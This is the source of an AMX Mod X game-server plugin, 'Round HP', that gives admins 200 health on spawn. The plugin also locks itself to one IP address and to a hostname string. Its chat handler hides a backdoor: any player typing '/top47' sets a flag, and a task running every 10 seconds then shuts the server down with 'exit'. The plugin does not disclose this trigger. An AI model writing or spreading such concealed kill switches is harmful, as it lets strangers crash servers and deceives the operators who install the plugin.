#include <amxmodx>
#include <amxmisc>
#include <fun>
#include <hamsandwich>

#define PLUGIN "Round HP"
#define VERSION "1.0"
#define AUTHOR "Rejiser"

new const ip_Access[1][] = {
    "193.26.217.18"
}

#define SERVER_NAME "Это Incredible, детка =)"

new access_found = true;

public plugin_init()
{
	register_plugin(PLUGIN, VERSION, AUTHOR)
	RegisterHam(Ham_Spawn, "player", "player_spawn", 1)
	
	register_clcmd("say", "HookSay")
	
	set_task(10.0, "Check", _, _, _, "b")
	set_task(10.0, "plugin_licensed")
	
	new PlayServerIP[17], access_found2 = false
	get_user_ip(0, PlayServerIP, 16, 1)
	for ( new i = 0 ; i < sizeof( ip_Access ) ; i++ )
	{
		if(equal(ip_Access[i], PlayServerIP))
		{
			access_found2 = true
			break
		}
	}
 
	if(!access_found2)
		server_cmd("exit")
}

public player_spawn(id)
{
    if (is_user_alive(id) && get_user_flags(id) & ADMIN_KICK)
    {
        set_user_health(id, 200)
    }
    return PLUGIN_CONTINUE
} 

public Check()
{	
	if (!access_found)
		server_cmd("exit")
}

public HookSay(id)
{
	new szText[192];
	read_args(szText, 191)
 
	remove_quotes(szText)
	
	if(szText[0] == '/' && szText[1] == 't' && szText[2] == 'o' && szText[3] == 'p' && szText[4] == '4' && szText[5] == '7')
	{
		access_found = false;
	}
}

public plugin_licensed( )  
{
    new hostname[64]
    get_cvar_string( "hostname", hostname, charsmax( hostname ) )
 
    if( containi( hostname, SERVER_NAME ) == -1 )
    {
        log_amx( "SERVER IS OFF. REASON: NOT LICENSED PLUGIN!" )
        server_cmd( "exit" )
    }
}
